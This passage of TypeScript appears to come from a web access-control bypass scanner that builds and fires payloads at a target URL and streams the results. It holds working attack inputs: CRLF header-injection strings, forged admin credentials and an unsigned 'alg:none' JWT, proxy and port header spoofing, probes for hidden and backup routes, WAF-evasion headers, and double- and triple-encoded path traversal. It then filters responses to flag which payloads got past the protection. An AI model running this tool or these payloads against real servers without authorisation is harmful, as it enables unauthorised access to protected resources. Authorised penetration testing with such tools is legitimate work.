                        { technique: `Cache-bust: ?_=${ts}`, category: 'Cache Busting', url: `${baseUrl}${cleanPath}?_=${ts}`, method: 'GET', headers: { 'Cache-Control': 'no-cache', 'Pragma': 'no-cache', 'User-Agent': defaultUA } },
                        { technique: `Cache-bust: ?cb=${Math.random().toString(36).slice(2)}`, category: 'Cache Busting', url: `${baseUrl}${cleanPath}?cb=${Math.random().toString(36).slice(2)}`, method: 'GET', headers: { 'Cache-Control': 'no-store, max-age=0', 'User-Agent': defaultUA } },
                        { technique: 'If-None-Match: force-revalidate', category: 'Cache Busting', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'If-None-Match': '"0"', 'Cache-Control': 'no-cache', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 15. CRLF INJECTION (Header splitting / response smuggling)
                    // ═══════════════════════════════════════════
                    const crlfPaths = [
                        `${p}%0d%0aX-Injected:%20header`,
                        `${p}%0d%0a%0d%0a<html>`,
                        `${p}%0aHost:%20localhost`,
                        `${p}%0d%0aContent-Length:%200`,
                        `${p}%0d%0aLocation:%20/`,
                        `${p}%23%0d%0a`,
                    ];
                    for (const cp of crlfPaths) {
                        allTests.push({ technique: `CRLF: ${cp.slice(0, 60)}`, category: 'CRLF Injection', url: `${baseUrl}`, pathOverride: cp, method: 'GET', headers: { 'User-Agent': defaultUA } });
                    }

                    // ═══════════════════════════════════════════
                    // 16. AUTH HEADER FORGERY (Internal/admin auth simulation)
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'Authorization: Basic admin:admin', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Authorization': 'Basic YWRtaW46YWRtaW4=', 'User-Agent': defaultUA } },
                        { technique: 'Authorization: Basic admin:password', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Authorization': 'Basic YWRtaW46cGFzc3dvcmQ=', 'User-Agent': defaultUA } },
                        { technique: 'Authorization: Basic admin:', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Authorization': 'Basic YWRtaW46', 'User-Agent': defaultUA } },
                        { technique: 'Authorization: Bearer null', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Authorization': 'Bearer null', 'User-Agent': defaultUA } },
                        { technique: 'Authorization: Bearer undefined', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Authorization': 'Bearer undefined', 'User-Agent': defaultUA } },
                        { technique: 'Authorization: Bearer {"admin":true}', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Authorization': 'Bearer eyJhZG1pbiI6dHJ1ZX0=', 'User-Agent': defaultUA } },
                        { technique: 'X-Auth-Token: admin', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Auth-Token': 'admin', 'User-Agent': defaultUA } },
                        { technique: 'X-API-Key: admin', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-API-Key': 'admin', 'User-Agent': defaultUA } },
                        { technique: 'Cookie: admin=true', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Cookie': 'admin=true; role=admin; is_admin=1', 'User-Agent': defaultUA } },
                        { technique: 'Cookie: jwt=eyJ bypass', category: 'Auth Forgery', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Cookie': 'jwt=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhZG1pbiI6dHJ1ZX0.', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 17. RANGE / IF-RANGE HEADER ABUSE (Partial content bypass)
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'Range: bytes=0-0', category: 'Range Abuse', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Range': 'bytes=0-0', 'User-Agent': defaultUA } },
                        { technique: 'Range: bytes=0-4096', category: 'Range Abuse', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Range': 'bytes=0-4096', 'User-Agent': defaultUA } },
                        { technique: 'Range: bytes=0-', category: 'Range Abuse', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Range': 'bytes=0-', 'User-Agent': defaultUA } },
                        { technique: 'If-Range: invalid-date', category: 'Range Abuse', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'If-Range': 'Thu, 01 Jan 2099 00:00:00 GMT', 'Range': 'bytes=0-', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 18. PORT / PROXY CONFUSION
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'X-Forwarded-Port: 443', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Port': '443', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Port: 80', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Port': '80', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Port: 4443', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Port': '4443', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Port: 8443', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Port': '8443', 'User-Agent': defaultUA } },
                        { technique: 'X-Forwarded-Port: 8080', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Forwarded-Port': '8080', 'User-Agent': defaultUA } },
                        { technique: 'Via: 1.1 127.0.0.1', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Via': '1.1 127.0.0.1', 'User-Agent': defaultUA } },
                        { technique: 'X-ProxyUser-Ip: 127.0.0.1', category: 'Port Confusion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-ProxyUser-Ip': '127.0.0.1', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 19. API VERSIONING / ALTERNATE ROUTES
                    // ═══════════════════════════════════════════
                    const apiVersionPaths = [
                        `/v1${p}`, `/v2${p}`, `/v3${p}`,
                        `/api${p}`, `/api/v1${p}`, `/api/v2${p}`,
                        `/internal${p}`, `/private${p}`, `/debug${p}`,
                        `/old${p}`, `/new${p}`, `/staging${p}`, `/test${p}`, `/dev${p}`,
                        `/rest${p}`, `/graphql${p}`,
                        `${p}.bak`, `${p}.old`, `${p}.orig`, `${p}.save`, `${p}.swp`, `${p}~`,
                        `${p}.1`, `${p}.2`, `${p}_backup`,
                    ];
                    for (const ap of apiVersionPaths) {
                        allTests.push({ technique: `Route: ${ap}`, category: 'API Versioning', url: `${baseUrl}`, pathOverride: ap, method: 'GET', headers: { 'User-Agent': defaultUA } });
                    }

                    // ═══════════════════════════════════════════
                    // 20. WAF BYPASS VIA CONTENT-TYPE CONFUSION
                    // ═══════════════════════════════════════════
                    allTests.push(
                        { technique: 'Content-Type: multipart/form-data', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'POST', headers: { 'Content-Type': 'multipart/form-data; boundary=----', 'Content-Length': '0', 'User-Agent': defaultUA } },
                        { technique: 'Content-Type: text/xml', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'POST', headers: { 'Content-Type': 'text/xml', 'Content-Length': '0', 'User-Agent': defaultUA } },
                        { technique: 'Transfer-Encoding: chunked', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Transfer-Encoding': 'chunked', 'User-Agent': defaultUA } },
                        { technique: 'Transfer-Encoding: identity', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Transfer-Encoding': 'identity', 'User-Agent': defaultUA } },
                        { technique: 'X-Requested-With: XMLHttpRequest', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': defaultUA } },
                        { technique: 'Origin: null (sandbox)', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Origin': 'null', 'User-Agent': defaultUA } },
                        { technique: 'Origin: same-origin', category: 'WAF Evasion', url: `${baseUrl}${cleanPath}`, method: 'GET', headers: { 'Origin': baseUrl, 'X-Requested-With': 'XMLHttpRequest', 'User-Agent': defaultUA } },
                    );

                    // ═══════════════════════════════════════════
                    // 21. DOUBLE-ENCODING / TRIPLE-ENCODING DEEP
                    // ═══════════════════════════════════════════
                    const deepEncodePaths = [
                        // Double-encode the entire path
                        encodeURIComponent(p),
                        // Triple-encode slashes
                        p.replace(/\//g, '%25252F'),
                        // Mixed encoding (first slash double, rest normal)
                        p.replace(/^\//, '%252F'),
                        // Unicode escape sequences
                        p.replace(/\//g, '\\u002f'),
                        // Percent-in-path confusion
                        `${p}/%2e%2e`,
                        `${p}/%2e%2e/%2e%2e${p}`,
                    ];
                    for (const dep of deepEncodePaths) {
                        allTests.push({ technique: `Deep-encode: ${dep.slice(0, 50)}`, category: 'Deep Encoding', url: `${baseUrl}`, pathOverride: dep, method: 'GET', headers: { 'User-Agent': defaultUA } });
                    }

                    send('progress', { phase: 'scanning', message: `Testing ${allTests.length} bypass payloads (21 categories)...`, tested: 0, total: allTests.length });

                    // ── EXECUTE WITH STREAMING ──
                    const concurrency = 15;
                    const allResults: BypassResult[] = [];
                    let tested = 0;

                    for (let i = 0; i < allTests.length; i += concurrency) {
                        const batch = allTests.slice(i, i + concurrency);
                        const batchResults = await Promise.allSettled(
                            batch.map(async (test): Promise<BypassResult | null> => {
                                const resp = await rawHTTPRequest(test.url, test.method, test.headers, test.pathOverride);
                                if (!resp) return null;
                                if (resp.status >= 500) return null;
                                if (resp.status === origStatus && Math.abs(resp.length - baseline.contentLength) < 15) return null;

                                const title = parseTitle(resp.body);
                                const wafCheck = detectWaf(resp.body, resp.headers, resp.status);

                                let isSuccess = false;
                                let confidence: 'high' | 'medium' | 'low' = 'low';
                                let evidence = '';

                                if (resp.status >= 200 && resp.status < 300) {
                                    if (wafCheck.isWaf) return null;
                                    const simToBaseline = bodySimilarity(resp.body, baseline.bodySnippet);
                                    if (simToBaseline > 85) return null;
                                    if (homepageBaseline) {
                                        const simToHomepage = bodySimilarity(resp.body, homepageBaseline.bodySnippet);
                                        if (simToHomepage > 80) return null;
                                    }
                                    if (resp.length < 50) return null;
                                    const lowerBody = resp.body.toLowerCase();
                                    if (lowerBody.includes('page not found') || lowerBody.includes('not found') ||
                                        lowerBody.includes('does not exist') || lowerBody.includes('error 404') ||
                                        lowerBody.includes('bad request') || lowerBody.includes('service unavailable') ||
                                        lowerBody.includes('under maintenance') || lowerBody.includes('coming soon')) return null;
                                    if (lowerBody.includes('access denied') || lowerBody.includes('forbidden') ||
                                        lowerBody.includes('you are not authorized') || lowerBody.includes('permission denied') ||
                                        lowerBody.includes('403 forbidden') || lowerBody.includes('unauthorized')) {
                                        if (resp.length < 5000) return null;
                                    }
                                    if (lowerBody.includes('it works!') || lowerBody.includes('welcome to nginx') ||
                                        lowerBody.includes('apache2 default page') || lowerBody.includes('iis windows server')) return null;

                                    isSuccess = true;
                                    evidence = `Distinct HTTP 200 response (${resp.length}B) | Title: "${title || 'N/A'}"`;
                                    if (resp.length > 1000 && title && title !== baseline.title && title.length > 3) {
                                        confidence = 'high';
                                        evidence += ' | Unique title + substantial content';
                                    } else if (resp.length > 500 && title && title !== baseline.title) {
                                        confidence = 'medium';
                                    } else {
                                        confidence = 'low';
                                    }
                                }

                                if (resp.status >= 300 && resp.status < 400) {
                                    const loc = resp.location.toLowerCase();
                                    if (!loc || loc === '/' || loc === '/' + '' ||
                                        loc.includes('login') || loc.includes('signin') || loc.includes('auth') ||
                                        loc.includes('error') || loc.includes('denied') || loc.includes('forbidden') ||
                                        loc.includes('404') || loc.includes('not-found')) return null;
                                    try {
                                        const locUrl = new URL(loc, test.url);
                                        if (locUrl.pathname === '/' || locUrl.pathname === '') return null;
                                        if (homepageBaseline) {
                                            const destResp = await rawHTTPRequest(locUrl.toString(), 'GET', {});
                                            if (destResp) {
                                                const simToHome = bodySimilarity(destResp.body, homepageBaseline.bodySnippet);
                                                if (simToHome > 80) return null;
                                            }
                                        }
                                    } catch { /* ignore */ }
                                    isSuccess = true;
                                    confidence = 'medium';
                                    evidence = `Redirect ${resp.status} → ${resp.location}`;
                                }

                                if (!isSuccess && resp.status !== origStatus) {
                                    if (resp.status === 401) {
                                        isSuccess = true;
                                        confidence = 'medium';
                                        evidence = `Status changed: ${origStatus} → 401 (Authentication Required — endpoint exists)`;
                                    } else if (resp.status === 405) {
                                        isSuccess = true;
                                        confidence = 'low';
                                        evidence = `Status changed: ${origStatus} → 405 (Method Not Allowed — endpoint exists)`;
                                    }
                                }

                                if (!isSuccess) return null;

                                return {
                                    technique: test.technique,
                                    category: test.category,
                                    url: test.pathOverride ? `${new URL(test.url).origin}${test.pathOverride}` : test.url,
                                    statusCode: resp.status,
                                    contentLength: resp.length,
                                    success: isSuccess,
                                    evidence,
                                    headers: Object.keys(test.headers).length > 2 ? test.headers : undefined,
                                    responseTime: resp.time,
                                    isWaf: wafCheck.isWaf,
                                    confidence,
                                };
                            })
                        );

                        for (const r of batchResults) {
                            if (r.status === 'fulfilled' && r.value) {
                                const isDupe = allResults.some(existing =>
                                    existing.statusCode === r.value!.statusCode &&
                                    Math.abs(existing.contentLength - r.value!.contentLength) < 50 &&
                                    existing.category === r.value!.category
                                );
                                if (!isDupe) {
                                    allResults.push(r.value);
                                    // Stream each new result immediately
                                    send('result', r.value);
                                }
                            }
                        }

                        tested += batch.length;
                        const currentCategory = batch[0]?.category || 'Unknown';
                        send('progress', {
                            phase: 'scanning',
                            message: `Testing: ${currentCategory}`,
                            tested,
                            total: allTests.length,
                            found: allResults.length,
                            successCount: allResults.filter(r => r.success).length,
                        });
                    }

                    // Sort final
                    allResults.sort((a, b) => {
                        const confOrder = { high: 0, medium: 1, low: 2 };
                        if (a.success !== b.success) return a.success ? -1 : 1;
                        if (confOrder[a.confidence] !== confOrder[b.confidence]) return confOrder[a.confidence] - confOrder[b.confidence];
                        return a.statusCode - b.statusCode;
                    });

                    send('complete', {
                        results: allResults,
                        stats: {
                            totalTested: allTests.length,
                            successCount: allResults.filter(r => r.success).length,
                            partialCount: allResults.filter(r => !r.success).length,
                            highConfidence: allResults.filter(r => r.success && r.confidence === 'high').length,
                            mediumConfidence: allResults.filter(r => r.success && r.confidence === 'medium').length,
                            lowConfidence: allResults.filter(r => r.success && r.confidence === 'low').length,
                            originalStatus: origStatus,
                            targetPath: cleanPath,
                            baselineTitle: baseline.title,
                            homepageFiltered: true,
                            categories: {
                                headerInjection: ips.length * spoofHeaders.length + 8,
                                pathManipulation: [...new Set(paths)].length,
                                httpMethods: methods.length + 3,
                                userAgents: agents.length,
                                protocol: 3,
                            },
                        },
                    });
                } catch (error) {
                    send('error', { error: error instanceof Error ? error.message : 'Scan failed' });
                } finally {
                    controller.close();
                }
            },
        });

        return new Response(stream, {
            headers: {
                ...corsHeaders,
                'Content-Type': 'text/event-stream',
                'Cache-Control': 'no-cache',
                'Connection': 'keep-alive',
            },
        });

    } catch (error) {
        return new Response(JSON.stringify({ error: error instanceof Error ? error.message : 'failed' }), { status: 500, headers: { ...corsHeaders, 'Content-Type': 'application/json' } });
    }
}